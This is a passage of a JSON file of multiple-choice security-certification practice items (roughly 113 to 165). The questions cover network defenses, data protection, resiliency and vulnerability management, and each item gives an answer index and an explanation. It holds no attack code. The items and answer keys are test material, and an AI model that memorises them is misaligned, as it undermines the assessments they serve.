    "Between the internet router and the load balancer",
    "On the management network for the load balancer",
    "On the internet side of the perimeter firewall",
    "Between the load balancer and the web servers"
   ],
   "a": 3,
   "e": "Because the load balancer offloads TLS decryption, requests travel in plain text only on the segment between it and the web servers, so a sensor placed there can inspect their content. A sensor between the internet router and the load balancer sees only encrypted TLS traffic, which it cannot read without the keys.",
   "d": 3
  },
  {
   "id": 114,
   "t": "intrusion-prevention",
   "x": "A hospital places an intrusion prevention system inline between its internet firewall and its patient portal. Leadership rules that keeping the portal available to patients comes first, even during an IPS failure. How should the IPS be configured to behave when it fails?",
   "o": [
    "Pass traffic through without inspection until it recovers",
    "Block all traffic on the link until it recovers",
    "Block only new connections to the portal until it recovers",
    "Send traffic to an IDS that blocks attacks until it recovers"
   ],
   "a": 0,
   "e": "An inline device that fails open keeps passing traffic without inspection when it crashes, which preserves availability at the cost of security during the outage, matching leadership's decision. Blocking all traffic until recovery is the fail-closed behavior, which favors security and would cut patients off from the portal.",
   "d": 3
  },
  {
   "id": 115,
   "t": "port-security",
   "x": "Visitors in a company's lobby and conference rooms can plug laptops into wall jacks and get full network access. The company wants each jack to pass traffic only after the user or device authenticates against the corporate directory. What should it configure on the switches?",
   "o": [
    "802.1X port-based network access control",
    "DHCP disabled on ports serving those jacks",
    "Static IP addresses for authorized laptops",
    "A separate VLAN for every wall jack"
   ],
   "a": 0,
   "e": "802.1X keeps a switch port from passing user traffic until the connected user or device authenticates, with the switch relaying credentials to an authentication server tied to the directory. Static IP addresses do not authenticate anything, because a visitor can type the same address into a laptop by hand.",
   "d": 4
  },
  {
   "id": 116,
   "t": "secure-communication",
   "x": "A company opens a branch office and wants every device there to reach servers at headquarters over the internet without installing software on the devices. All traffic between the two sites must be encrypted. Which solution fits?",
   "o": [
    "A site-to-site IPsec tunnel between the two firewalls",
    "HTTPS on every web application at headquarters",
    "A remote access VPN client on each branch device",
    "An always-on VPN profile on each branch laptop"
   ],
   "a": 0,
   "e": "A site-to-site VPN uses the firewalls or routers at each location as tunnel endpoints, so all traffic between the offices is encapsulated and encrypted with no software on the branch devices. A remote access VPN client also encrypts traffic, but it must be installed and run on every device, which the company wants to avoid.",
   "d": 3
  },
  {
   "id": 117,
   "t": "secure-communication",
   "x": "Field engineers often work from customer sites whose firewalls block all outbound traffic except HTTPS, and their IPsec VPN connections fail there. Which change lets them keep reaching the corporate network securely?",
   "o": [
    "Remote desktop exposed directly to the internet",
    "An SSL/TLS VPN that runs over TCP port 443",
    "IPsec in transport mode instead of tunnel mode",
    "A site-to-site VPN from each customer's firewall"
   ],
   "a": 1,
   "e": "An SSL/TLS VPN uses the same TCP port 443 as HTTPS, so it passes through firewalls that allow web traffic while still encrypting the session. IPsec in transport mode changes which parts of each packet are protected, but it is still IPsec traffic, which the customer firewalls block.",
   "d": 3
  },
  {
   "id": 118,
   "t": "secure-protocols",
   "x": "A payroll company receives employee files from its clients through an FTP server, and a packet capture shows client passwords and file contents in clear text. The company wants clients to keep a familiar file transfer workflow. Which change addresses the problem?",
   "o": [
    "Keep FTP and require longer passwords that change every 30 days",
    "Accept uploads through an HTTP form on the company website",
    "Move transfers to TFTP, which uses UDP and needs no client login",
    "Move transfers to SFTP, which runs inside an encrypted SSH session"
   ],
   "a": 3,
   "e": "SFTP carries logins and file contents inside an SSH connection, so both are encrypted in transit while clients keep a familiar transfer process. Longer FTP passwords are still sent in clear text, so anyone capturing the traffic can read them.",
   "d": 3
  },
  {
   "id": 119,
   "t": "access-controls-d3",
   "x": "A backup application runs under a service account that belongs to the domain administrators group because that was easiest during installation. The software only needs to read files on three file servers and write to one backup share. What should the administrator do?",
   "o": [
    "Convert the service account into an interactive user account",
    "Grant only those read and write rights and remove the admin membership",
    "Rename the account so attackers cannot recognize its purpose",
    "Keep the admin membership but give the account a longer password"
   ],
   "a": 1,
   "e": "Least privilege gives an account only the permissions its job requires, so the service account should hold read rights on the three file servers and write rights on the backup share and nothing more. A longer password makes the account harder to guess, but anyone who compromises the backup application would still inherit full domain administrator rights.",
   "d": 3
  },
  {
   "id": 120,
   "t": "access-controls-d3",
   "x": "A systems administrator reads email and browses the web while signed in with an account that has full administrative rights on every server. The security team asks the administrator to use a standard account for daily work and a separate account only for administration. What is the main benefit?",
   "o": [
    "It satisfies separation of duties for the administrator",
    "Malware from a phishing email runs with standard rights, not admin rights",
    "The admin account can skip MFA, since it is used less often",
    "Phishing emails can no longer reach the administrator's inbox"
   ],
   "a": 1,
   "e": "Least privilege applies to administrators too, so doing daily work under a standard account means malware launched from an email or website runs with limited rights instead of control over every server. Separation of duties splits a task between different people, so one person holding two accounts does not provide it.",
   "d": 3
  },
  {
   "id": 121,
   "t": "data-types-and-classifications",
   "x": "A hospital classifies its medication-dispensing schedule so that systems holding it get redundant servers and around-the-clock monitoring, because nurses cannot do their work if it is unavailable. The schedule is not secret and contains no patient names. Which classification best fits this data?",
   "o": [
    "Confidential",
    "Critical",
    "Sensitive",
    "Restricted"
   ],
   "a": 1,
   "e": "Critical data must always be available, so its classification drives uptime controls such as redundancy and monitoring rather than secrecy. Confidential data needs added access controls to keep it private, which is not the concern for a schedule that is not secret.",
   "d": 3
  },
  {
   "id": 122,
   "t": "data-types-and-classifications",
   "x": "A retailer that sells only within the United States begins storing customers' card numbers so they can check out faster on return visits. Which standard sets the security requirements the retailer must now meet for that data?",
   "o": [
    "GDPR",
    "NIST CSF",
    "HIPAA",
    "PCI DSS"
   ],
   "a": 3,
   "e": "The Payment Card Industry Data Security Standard governs how merchants store, process and transmit cardholder data, so it applies once the retailer keeps card numbers. HIPAA protects health information held by health care organizations and their business associates, not payment card data.",
   "d": 3
  },
  {
   "id": 123,
   "t": "states-of-data",
   "x": "Malware on a pharmacy's checkout terminals reads card numbers from memory while the payment application processes them. The pharmacy already encrypts card data on disk and across its network. Why did that encryption fail to stop the attack?",
   "o": [
    "Disk encryption keys are held in memory by the application",
    "Network encryption ends at the store's perimeter firewall",
    "Card data on disk was hashed rather than encrypted",
    "Data must be readable in memory while it is being processed"
   ],
   "a": 3,
   "e": "Data in use sits in memory and the processor in readable form while an application works on it, so encryption at rest and in transit does not protect it at that moment, and memory-scraping malware targets exactly that state. Where network encryption ends affects data in transit, but these attackers read the card numbers from the terminals' memory, not from the network.",
   "d": 3
  },
  {
   "id": 124,
   "t": "protecting-data",
   "x": "A ride-hailing app lets riders pay without the real card number ever being stored in the app or sent to drivers' phones. For each ride, a payment service issues a single-use substitute value that only it can map back to the card. Which technique is this?",
   "o": [
    "Tokenization",
    "Obfuscation",
    "Hashing",
    "Data masking"
   ],
   "a": 0,
   "e": "Tokenization replaces sensitive data with a token that has no value on its own, and only the token service can map it back to the real card number, so a captured token cannot be reused elsewhere. Hashing also produces a substitute value, but it is one-way, so the payment service could not recover the card number to charge it.",
   "d": 3
  },
  {
   "id": 125,
   "t": "obfuscation-d3",
   "x": "Help desk agents at an insurer verify callers using the last four digits of their Social Security number, but agents should never see the full number. The claims system still stores and uses the complete value. Which technique should the help desk screen apply?",
   "o": [
    "Encryption at rest",
    "Data masking",
    "Hashing",
    "Tokenization"
   ],
   "a": 1,
   "e": "Data masking hides part of a value when it is displayed, such as all but the last four digits, while the complete value stays available to the systems that need it. Tokenization swaps the stored value itself for a substitute, but the requirement here is only to limit what agents see on screen.",
   "d": 3
  },
  {
   "id": 126,
   "t": "protecting-data",
   "x": "A defense supplier wants engineers to open design files on company laptops only while the laptops are inside its two facilities. When a laptop's reported location is anywhere else, access to those files should be blocked. Which control fits?",
   "o": [
    "Tokenization",
    "Geofencing",
    "Time-of-day restrictions",
    "Data masking"
   ],
   "a": 1,
   "e": "Geofencing uses location data such as GPS, IP subnet or nearby Wi-Fi networks to allow or deny access based on where a device is, which matches blocking design files outside the facilities. Time-of-day restrictions limit when access is allowed, not where the device is.",
   "d": 3
  },
  {
   "id": 127,
   "t": "protecting-data",
   "x": "Developers embed an API key in their web application's client-side script and run the script through an obfuscation tool before release. They tell the security team the key is now protected. Why does the security team disagree?",
   "o": [
    "Obfuscated code still runs, so its key can be recovered by analysis",
    "Obfuscation encrypts the key, but the decryption key is public",
    "Obfuscation applies only to stored data, not to running code",
    "Obfuscation hashes the key, so the API can no longer verify it"
   ],
   "a": 0,
   "e": "Obfuscation makes code or data hard for a person to read while it keeps working the same way, so anyone willing to analyze the script can still pull out the embedded key; it slows an attacker down but does not keep a secret safe. Obfuscation does not encrypt anything, so there is no decryption key involved.",
   "d": 3
  },
  {
   "id": 128,
   "t": "hashing-and-digital-signatures-d3",
   "x": "A lab sends nightly result files to a partner hospital. The hospital wants a quick way to confirm that each file it receives is identical to the file the lab sent, without access to the lab's systems. Which method supports this?",
   "o": [
    "Comparing hashes made before and after the transfer",
    "Tokenizing the patient identifiers in each file",
    "Masking the sensitive fields in each file",
    "Geofencing the server that receives the files"
   ],
   "a": 0,
   "e": "A hash is a fixed-length digest that changes completely if any part of the input changes, so matching hashes computed by the lab and by the hospital show the file arrived unaltered. Tokenizing patient identifiers protects their confidentiality, but it says nothing about whether the rest of the file changed.",
   "d": 3
  },
  {
   "id": 129,
   "t": "data-roles-and-responsibilities",
   "x": "After a breach of the HR system, auditors ask who was accountable for the employee records it held. The HR director set the records' classification and approved every access request, while IT staff ran the servers and backups. Which role made the HR director accountable?",
   "o": [
    "Data subject",
    "Data processor",
    "Data owner",
    "Data custodian"
   ],
   "a": 2,
   "e": "The data owner is the senior person accountable for a category of data, including its classification and who may use it, which describes the HR director. IT staff running the servers and backups act as data custodians, carrying out the protections the owner requires without holding that accountability.",
   "d": 3
  },
  {
   "id": 130,
   "t": "data-roles-and-responsibilities",
   "x": "A hospital hires a transcription company to turn doctors' recorded notes into text. The hospital decides what is recorded and why, and the transcription company handles the recordings only as the hospital instructs. Which role does the hospital hold?",
   "o": [
    "Data subject",
    "Data controller",
    "Data processor",
    "Data custodian"
   ],
   "a": 1,
   "e": "The data controller decides why and how personal data is processed, which is the hospital's role, while the transcription company acts as the data processor on its instructions. A data custodian protects data day to day, for example by managing storage and access, but does not decide the purpose of processing.",
   "d": 3
  },
  {
   "id": 131,
   "t": "data-roles-and-responsibilities",
   "x": "A school district's registrar decides which staff may view student records. The district's storage team keeps those records on encrypted volumes, runs the nightly backups and grants access exactly as the registrar approves. Which role does the storage team fill?",
   "o": [
    "Data subject",
    "Data owner",
    "Data custodian",
    "Data controller"
   ],
   "a": 2,
   "e": "A data custodian handles the day-to-day protection of data, such as storage, encryption, backups and enforcing access decisions, on behalf of the owner. The registrar, who decides who may view the records, is the data owner; the storage team carries out those decisions.",
   "d": 3
  },
  {
   "id": 132,
   "t": "resiliency",
   "x": "A company runs its order database on three servers that share one storage array, are aware of each other and appear to applications as a single server. Its web tier uses a separate device that spreads requests across five web servers that do not know about each other. Which terms describe these two designs?",
   "o": [
    "Load balancing for the database and clustering for the web tier",
    "Load balancing for both the database and the web tier",
    "Clustering for the database and load balancing for the web tier",
    "Clustering for both the database and the web tier"
   ],
   "a": 2,
   "e": "Clustered servers are aware of each other, usually share storage and appear to clients as one system, which describes the database servers. A load balancer is a central device that distributes requests to servers that do not need to know about each other, so the web tier is load balanced rather than clustered.",
   "d": 3
  },
  {
   "id": 133,
   "t": "resiliency",
   "x": "A regional insurer needs a recovery site it can bring online within a few days of a disaster. A fully mirrored facility is too expensive, and an empty building would take weeks to equip. Which option fits?",
   "o": [
    "A cold site",
    "A warm site",
    "A second rack in the primary data center",
    "A hot site"
   ],
   "a": 1,
   "e": "A warm site has some hardware and possibly some data in place, so it costs less than a hot site and can be ready in days rather than the weeks a cold site needs. A hot site mirrors the primary data center and is ready almost immediately, but that is the expensive option the insurer has ruled out.",
   "d": 3
  },
  {
   "id": 134,
   "t": "resiliency",
   "x": "A coastal company's primary data center and its hot site are 15 miles apart. A hurricane floods the area and takes both sites offline for a week. Which change best addresses the weakness this event exposed?",
   "o": [
    "Add a second internet provider at the primary data center",
    "Relocate the hot site to a region far from the primary site",
    "Replicate data to the hot site more often during the day",
    "Upgrade the hot site's UPS units to run for several hours"
   ],
   "a": 1,
   "e": "Geographic dispersion places recovery sites far enough apart that one regional event, such as a hurricane or flood, is unlikely to affect both, which is an environmental consideration when choosing a site. More frequent replication keeps the hot site's data current, but it does not help when the same storm takes the hot site offline.",
   "d": 3
  },
  {
   "id": 135,
   "t": "resiliency",
   "x": "A streaming service runs entirely with one cloud provider. When that provider suffers a widespread outage, the service is down for hours, and the board asks for a design in which no single provider's outage stops the service. Which strategy meets this goal?",
   "o": [
    "Operating system platform diversity",
    "Additional availability zones",
    "A multicloud architecture",
    "Deployment across multiple regions"
   ],
   "a": 2,
   "e": "A multicloud design spreads the service across more than one provider, so an outage or security problem at one provider does not take everything down. Additional availability zones or regions protect against a failure in one data center or area, but the service still depends on that single provider.",
   "d": 3
  },
  {
   "id": 136,
   "t": "infrastructure-considerations",
   "x": "An online tax-filing service sees ten times its normal traffic in the week before the filing deadline and light traffic the rest of the year. It wants cloud instances added automatically when CPU load climbs and removed when demand falls, so it pays only for what it uses. Which capability provides this?",
   "o": [
    "Clustering",
    "Failover",
    "Load balancing",
    "Autoscaling"
   ],
   "a": 3,
   "e": "Autoscaling adds instances when a metric such as CPU load crosses a threshold and removes them when demand drops, which keeps the service responsive during peaks without paying for idle capacity. A load balancer spreads requests across the instances that already exist, but it does not create or remove them.",
   "d": 3
  },
  {
   "id": 137,
   "t": "backups",
   "x": "During a quarterly test, an administrator restores the customer database from last night's backup to an isolated server, and the files restore without errors. The test plan requires one more check before the test can be marked successful. What should that check confirm?",
   "o": [
    "The backup job log for that night shows no warnings",
    "The backup media is labeled with the correct date",
    "The application can open and use the restored data",
    "The restored files have the same names as the originals"
   ],
   "a": 2,
   "e": "Restoration testing proves that backups can be turned back into working systems, so the test is complete only when the application can open and use the restored data, not when files copy back without errors. A backup job log with no warnings shows that the backup ran, but it does not prove that the data can be restored and used.",
   "d": 3
  },
  {
   "id": 138,
   "t": "recovery-testing",
   "x": "A retailer connects its headquarters to two internet providers through separate routers. It wants to prove that if the primary link goes down, traffic moves to the secondary link on its own and store systems keep working. Which test should it schedule?",
   "o": [
    "Tabletop exercise",
    "Failover test",
    "Phishing simulation",
    "Backup restoration test"
   ],
   "a": 1,
   "e": "A failover test confirms that redundant components take over when a primary component fails, ideally automatically and without users noticing, which is what taking down the primary link would show. A tabletop exercise walks through the plan in discussion only, so it would not prove that the routers move traffic on their own.",
   "d": 3
  },
  {
   "id": 139,
   "t": "power-resiliency",
   "x": "A small data center installs a diesel generator as its only backup power source. During a test, the utility feed is cut, and every server reboots even though the generator is carrying the load about a minute later. What would have prevented the reboots?",
   "o": [
    "A UPS to carry the load until the generator takes over",
    "A larger generator with more fuel capacity",
    "A second generator on the same transfer switch",
    "A surge protector on each server's power cord"
   ],
   "a": 0,
   "e": "A generator needs time to start and stabilize, so a UPS supplies battery power during that gap and the servers never lose power; the generator then runs the load for as long as it has fuel. A larger generator would run longer, but it would start no faster, so the servers would still lose power during the gap.",
   "d": 3
  },
  {
   "id": 140,
   "t": "business-impact-analysis-d3",
   "x": "After an outage review, a clinic's leaders decide its scheduling system must be running again within four hours of a failure and must never lose more than 15 minutes of appointment changes. Which statement about the 15-minute limit is correct?",
   "o": [
    "It is the RPO, and it sets how fast the system must be restored",
    "It is the MTTR, and it sets how often data must be backed up",
    "It is the RPO, and it sets how often data must be backed up",
    "It is the RTO, and it sets how often data must be backed up"
   ],
   "a": 2,
   "e": "The recovery point objective is the maximum acceptable data loss measured in time, so a 15-minute RPO means backups or replication must capture changes at least every 15 minutes. The recovery time objective is the four-hour limit on downtime, a separate requirement from how much data can be lost.",
   "d": 3
  },
  {
   "id": 141,
   "t": "business-impact-analysis-d3",
   "x": "A company is choosing between two switch models. Model A fails on average once every 50,000 hours of operation, and Model B once every 80,000 hours. The company also plans a support contract that delivers replacement parts within two hours. Which statement is correct?",
   "o": [
    "Model B has the higher MTTR, and the contract lowers MTBF",
    "Model A has the higher MTBF, and the contract lowers MTTR",
    "Model B has the higher MTBF, and the contract lowers MTTR",
    "Model B has the higher MTBF, and the contract raises MTBF"
   ],
   "a": 2,
   "e": "Mean time between failures is the average operating time before a failure, so Model B's 80,000 hours is the higher MTBF and means fewer outages. Mean time to repair is the average time to restore a failed component, and faster parts delivery shortens it without changing how often the switch fails.",
   "d": 3
  },
  {
   "id": 142,
   "t": "capacity-planning",
   "x": "A company will move 2,000 office employees to remote work next month. Its VPN concentrator is licensed for 600 simultaneous sessions, and three technicians staff its help desk. Which activity should come before the move?",
   "o": [
    "Capacity planning for the expected demand",
    "Failover testing of the VPN concentrator",
    "A business impact analysis of remote work",
    "A tabletop exercise for a VPN outage"
   ],
   "a": 0,
   "e": "Capacity planning matches resources to expected demand, and both the concentrator's session limit and the help desk's staffing fall well short of 2,000 remote users. Failover testing shows whether a backup concentrator takes over when the primary fails, but it adds no capacity for the new demand.",
   "d": 3
  },
  {
   "id": 143,
   "t": "hardening-techniques",
   "x": "A sales manager's laptop, which holds customer contracts, is stolen from a car while powered off. The thief removes the drive and connects it to another computer. Which hardening measure, applied in advance, would keep the contracts unreadable?",
   "o": [
    "A host-based firewall",
    "Current operating system patches",
    "Full disk encryption",
    "Removal of unneeded applications"
   ],
   "a": 2,
   "e": "Full disk encryption protects every file on the drive at rest, so a drive moved to another computer cannot be read without the key. A host-based firewall filters network traffic to a running system; it does nothing for a drive that has been removed and read offline.",
   "d": 4
  },
  {
   "id": 144,
   "t": "hardening-techniques",
   "x": "A security team wants software on each database server that watches for buffer overflow attempts and unexpected changes to system settings, and stops the offending process before the change completes. Which control fits this requirement?",
   "o": [
    "Full disk encryption",
    "Host-based firewall",
    "Host-based intrusion prevention system",
    "Network-based intrusion detection system"
   ],
   "a": 2,
   "e": "A host-based intrusion prevention system runs on the server itself, where it can see process behavior such as buffer overflow attempts and changes to system settings, and it can block them. A network-based intrusion detection system sees only traffic on the wire and alerts without blocking, so it cannot stop a local change on the server.",
   "d": 4
  },
  {
   "id": 145,
   "t": "mitigation-techniques",
   "x": "When an employee's laptop connects to the office network, a posture check finds that its antivirus signatures are six weeks old and two security patches are missing. What should the network access control system do with the laptop?",
   "o": [
    "Grant full access and send the employee a reminder email",
    "Place it on a quarantine VLAN with access only to update servers",
    "Erase the laptop remotely and reimage it from the baseline",
    "Disable the employee's directory account until IT reviews it"
   ],
   "a": 1,
   "e": "Isolating a noncompliant device on a quarantine or remediation VLAN lets it reach only the servers it needs to update, and NAC checks it again once it is fixed. Granting full access defeats the purpose of the posture check, because the out-of-date laptop would sit on the same network as everything else.",
   "d": 4
  },
  {
   "id": 146,
   "t": "segmentation-and-access-control",
   "x": "A retailer runs its point-of-sale terminals, office PCs, and guest Wi-Fi on one flat network. Its PCI DSS assessor says every system on that network is in scope for the card data requirements. Which change would most reduce the number of systems in scope?",
   "o": [
    "Full disk encryption on every office PC",
    "Segmenting the card systems from the rest of the network",
    "Multifactor authentication for every network sign-in",
    "Antivirus on every point-of-sale terminal"
   ],
   "a": 1,
   "e": "Segmentation isolates the systems that store, process, or transmit card data, so systems on other segments can fall outside the assessment when traffic between them is controlled. Encrypting office PCs or adding MFA improves security, but those systems stay on the same flat network and remain in scope.",
   "d": 4
  },
  {
   "id": 147,
   "t": "segmentation-and-access-control",
   "x": "A company lets employees install most software they need, but attackers have recently used a specific free remote-access tool to control compromised workstations. The security team wants to stop that one tool from running while everything else keeps working. Which control should it use?",
   "o": [
    "Code signing for internal tools",
    "An application block list",
    "A sandbox for new software",
    "An application allow list"
   ],
   "a": 1,
   "e": "A block list names specific applications that may not run and allows everything else, which matches a policy that targets one known tool. An application allow list would stop the remote-access tool too, but it would also block every program not on the approved list, which this company does not want.",
   "d": 4
  },
  {
   "id": 148,
   "t": "deception-and-disruption",
   "x": "A company adds a dozen fictitious customers, each with a unique email address that no real person uses, to its customer database. Months later, one of those addresses starts receiving phishing messages. What did the fictitious records serve as?",
   "o": [
    "Honeynets",
    "Honeyfiles",
    "Honeypots",
    "Honeytokens"
   ],
   "a": 3,
   "e": "Honeytokens are traceable fake data, such as made-up database records or email addresses, that reveal when data has leaked and often where it came from. A honeyfile is a decoy file that raises an alert when someone opens it; these decoys are records inside a live database, and the leak showed up when someone outside the company used them.",
   "d": 4
  },
  {
   "id": 149,
   "t": "endpoint-security",
   "x": "A company already runs EDR on its laptops. Analysts now want one platform that correlates endpoint activity with email, network, and cloud telemetry, so a phishing message, a malicious login, and an infected laptop appear as a single incident. Which solution fits?",
   "o": [
    "Signature-based antivirus",
    "Host-based intrusion prevention",
    "Endpoint detection and response",
    "Extended detection and response"
   ],
   "a": 3,
   "e": "Extended detection and response builds on EDR by correlating data from endpoints, email, network, and cloud sources, which reduces false alarms and speeds up investigations. Endpoint detection and response is what the company already has; it watches individual hosts closely but does not join their activity with the other sources.",
   "d": 4
  },
  {
   "id": 150,
   "t": "wireless-security-settings",
   "x": "A company enables 802.1X on its wired network. When a laptop connects, the switch blocks all of its traffic except sign-in messages, forwards its credentials to an AAA server, and opens the port only after that server approves. Which 802.1X role does the switch play?",
   "o": [
    "Supplicant",
    "Authenticator",
    "Authentication server",
    "Identity provider"
   ],
   "a": 1,
   "e": "In 802.1X, the switch or wireless access point is the authenticator: it controls the port and relays credentials between the device and the AAA server. The supplicant is the software on the laptop that requests access, and the authentication server is the AAA server that makes the decision.",
   "d": 4
  },
  {
   "id": 151,
   "t": "monitoring-data",
   "x": "A clinic wants to stop staff from copying files that contain patient record numbers to USB drives, while still letting them copy other files. Which solution meets this requirement?",
   "o": [
    "Endpoint DLP on each workstation",
    "Network DLP at the internet gateway",
    "Blocking all USB storage devices",
    "Full disk encryption on each workstation"
   ],
   "a": 0,
   "e": "Endpoint DLP runs on the device, where it can inspect files as they are written to removable media and block only those that match sensitive patterns. Network DLP at the internet gateway sees data that crosses the network, so it never inspects a file copied straight to a USB drive.",
   "d": 4
  },
  {
   "id": 152,
   "t": "web-filtering",
   "x": "Most of a company's employees work remotely and connect to the office VPN only when they need an internal application. The company must apply its web content rules to their laptops wherever they browse. Which approach fits best?",
   "o": [
    "Agent-based filtering on every device",
    "A web application firewall for the website",
    "URL categories on the office firewall",
    "A forward proxy at the head office"
   ],
   "a": 0,
   "e": "A content filtering agent applies policy on the device itself and is managed from a central console, so the rules follow the laptop to home and hotel networks. A forward proxy at the head office filters only traffic that passes through it, which misses most of these users' browsing.",
   "d": 4
  },
  {
   "id": 153,
   "t": "email-security",
   "x": "A bank publishes SPF and DKIM records, yet customers still receive messages that fake its domain, because receiving servers handle failed checks in different ways. The bank wants receivers to reject failing messages and send it reports about them. What should it publish?",
   "o": [
    "An S/MIME certificate",
    "A new DKIM signing key",
    "A DMARC record",
    "A stricter SPF record"
   ],
   "a": 2,
   "e": "DMARC tells receiving servers what to do with messages that fail SPF or DKIM checks, such as quarantine or reject them, and where to send reports about them. A stricter SPF record still leaves the handling of failures up to each receiver and does not produce any reports for the bank.",
   "d": 4
  },
  {
   "id": 154,
   "t": "firewall-types-d4",
   "x": "A company's firewall allows outbound TCP port 443 for web browsing. Employees have started using an unapproved file-sharing tool that sends its traffic over the same port. How can the firewall block the tool without blocking web browsing?",
   "o": [
    "Filter at Layer 7 to identify the application",
    "Enable stateless filtering on the outbound rules",
    "Block the source IP addresses of the employees",
    "Add a Layer 4 rule that denies TCP port 443"
   ],
   "a": 0,
   "e": "Layer 7 filtering examines the application data inside the traffic, so the firewall can tell the file-sharing tool apart from web browsing on the same port. A Layer 4 rule sees only addresses and ports, so denying TCP port 443 would block all web browsing along with the tool.",
   "d": 4
  },
  {
   "id": 155,
   "t": "asset-management-d4",
   "x": "A marketing team buys a cloud file-sharing service with a company credit card and uploads customer lists to it. The security team learns of the service only when a customer complains about a data exposure. Which asset management practice would most likely have prevented this?",
   "o": [
    "Tagging hardware assets with tracking labels",
    "Scanning the internal network for unknown devices",
    "Requiring purchases to go through the procurement process",
    "Assigning each laptop to a named employee"
   ],
   "a": 2,
   "e": "A formal procurement process routes purchases, including software and cloud services, through approved channels where security can review the vendor before any data is shared. Scanning the internal network finds unknown devices on company infrastructure, but a cloud service bought with a credit card runs outside that network and would not appear.",
   "d": 4
  },
  {
   "id": 156,
   "t": "asset-management-d4",
   "x": "When employees leave a company, IT often cannot tell which laptops, phones, and hardware tokens each person was given, so some devices are never returned. Which practice would close this gap?",
   "o": [
    "Enumerating the components inside each device",
    "Recording each asset's assignment to a named user",
    "Sanitizing devices before they are reissued",
    "Classifying assets by hardware type"
   ],
   "a": 1,
   "e": "Assignment records which person holds each asset, so offboarding can produce an exact list of devices to collect and accountability is clear. Enumeration lists the parts inside a device, such as its CPU, memory, and drives; it does not record who the device was given to.",
   "d": 4
  },
  {
   "id": 157,
   "t": "asset-management-d4",
   "x": "A storage vendor warns that one model of solid-state drive can fail and corrupt data, and it asks customers to replace it. The IT team must find every laptop and server in its fleet that contains that model. Which asset tracking capability makes this quick?",
   "o": [
    "Asset tags on the outside of each device",
    "Enumeration of each device's components",
    "A classification of devices by type",
    "Assignment of each device to an owner"
   ],
   "a": 1,
   "e": "Enumeration breaks each asset down into its individual components, such as the CPU, memory, and storage drives, so the team can search the inventory for one drive model. Classifying devices by type shows which assets are laptops or servers, but not which drive each one contains.",
   "d": 4
  },
  {
   "id": 158,
   "t": "asset-management-d4",
   "x": "A school district plans to donate its old laptops, with their hard drives, to a local charity. The drives must stay usable, but none of the district's data can be recoverable from them. Which disposal method should the district use?",
   "o": [
    "Perform a quick format of each drive",
    "Sanitize the drives with a secure overwrite",
    "Shred the drives and obtain a certificate",
    "Degauss the drives before donating them"
   ],
   "a": 1,
   "e": "Sanitization, such as a secure overwrite or secure erase, removes the data while leaving the drive working, so the laptops can be reused. Degaussing erases a hard drive's magnetic data but also leaves the drive unable to function, which defeats the purpose of donating it.",
   "d": 4
  },
  {
   "id": 159,
   "t": "asset-management-d4",
   "x": "An IT team is decommissioning a file server and plans to wipe its drives the next day. A records manager points out that the server holds invoices the company must keep for seven years under tax law. What should the team do before wiping the drives?",
   "o": [
    "Move the invoices to storage that meets the retention period",
    "Encrypt the drives so the invoices cannot be read",
    "Delete the invoices and note the date in the asset record",
    "Shred the drives and obtain a certificate of destruction"
   ],
   "a": 0,
   "e": "Data retention requirements still apply when hardware is retired, so records that must be kept are moved to retained storage before the old media is sanitized or destroyed. A certificate of destruction proves the drives were destroyed, which here would document the loss of records the company was required to keep.",
   "d": 4
  },
  {
   "id": 160,
   "t": "vulnerability-scanning",
   "x": "Before a new feature is compiled, a developer runs a tool that reads the source code and flags a call to an unsafe string function that could lead to a buffer overflow. Which identification method is this?",
   "o": [
    "Fuzzing of the compiled code",
    "A vulnerability scan of the build server",
    "A penetration test",
    "Static code analysis"
   ],
   "a": 3,
   "e": "Static code analysis, also called SAST, reviews source code without running it and finds flaws such as unsafe functions, injection points, and buffer overflows early in development. Fuzzing is dynamic analysis: it sends random or malformed input to a running application, which cannot happen before the code is compiled.",
   "d": 4
  },
  {
   "id": 161,
   "t": "vulnerability-scanning",
   "x": "A hospital wants a weekly check of its servers for missing patches, open ports, and known vulnerabilities. The servers run patient systems, so nothing may attempt to exploit a flaw during the check. Which identification method fits?",
   "o": [
    "Dynamic analysis with fuzzing",
    "A bounty program",
    "Vulnerability scanning",
    "Penetration testing"
   ],
   "a": 2,
   "e": "A vulnerability scan looks for signs that a system may be vulnerable, such as missing patches and open ports, without attacking it, so it is safe to run on a regular schedule. A penetration test goes further and uses exploits to prove a flaw is real, which the hospital has ruled out for these servers.",
   "d": 4
  },
  {
   "id": 162,
   "t": "analyzing-vulnerabilities-d4",
   "x": "A scan reports two high-severity findings. One can be exploited only by someone with physical access to a server in a locked, badge-controlled data center. The other can be exploited remotely on the company's internet-facing VPN gateway. How should the team prioritize them?",
   "o": [
    "Fix the VPN gateway first, because remote attackers can reach it",
    "Fix neither yet, because high-severity findings are often inaccurate",
    "Fix the data center server first, because physical attacks cause more damage",
    "Fix both at the same time, because their severity ratings match"
   ],
   "a": 0,
   "e": "Severity assessment considers how exposed each vulnerable system is, and a flaw that anyone on the internet can reach is far more likely to be exploited than one behind physical access controls. Matching severity ratings describe the flaws in general; they do not account for the badge-controlled data center that already limits who can reach the server.",
   "d": 4
  },
  {
   "id": 163,
   "t": "penetration-testing-d4",
   "x": "A penetration test report shows that testers combined a medium-severity web server misconfiguration with a reused service account password to gain domain administrator access. The scanner had rated each finding separately as medium. How should the team treat these findings?",
   "o": [
    "Raise their priority, because the results proved they lead to full compromise",
    "Keep them at medium, because the scanner's ratings are the official severity",
    "Close them, because the testers already reported them to the vendor",
    "Lower their priority, because testers used techniques real attackers avoid"
   ],
   "a": 0,
   "e": "A penetration test report shows what an attacker can do in practice, and findings that chain together into domain administrator access deserve a higher priority than their individual ratings suggest. Keeping them at medium ignores the test's evidence that the combination is a direct path to full compromise.",
   "d": 4
  },
  {
   "id": 164,
   "t": "penetration-testing-d4",
   "x": "A software company wants independent security researchers around the world to keep testing its public web application, and it will pay a reward for each valid, previously unknown vulnerability they report. What should the company set up?",
   "o": [
    "A responsible disclosure policy",
    "A penetration test engagement",
    "A vulnerability scanning schedule",
    "A bounty program"
   ],
   "a": 3,
   "e": "A bounty program pays researchers for valid vulnerability reports, which keeps many independent testers looking at the application over time. A responsible disclosure policy tells researchers how to report a flaw and how long to wait before publishing, but on its own it offers no payment.",
   "d": 4
  },
  {
   "id": 165,
   "t": "penetration-testing-d4",
   "x": "A router manufacturer posts a page that explains how outside researchers should report security flaws, promises not to take legal action over good-faith reports, and asks researchers to wait 90 days before publishing details. The page states that reports are not paid. What has the manufacturer published?",
   "o": [
    "An acceptable use policy",
    "A responsible disclosure policy",
    "Rules of engagement",
    "A bounty program"
   ],
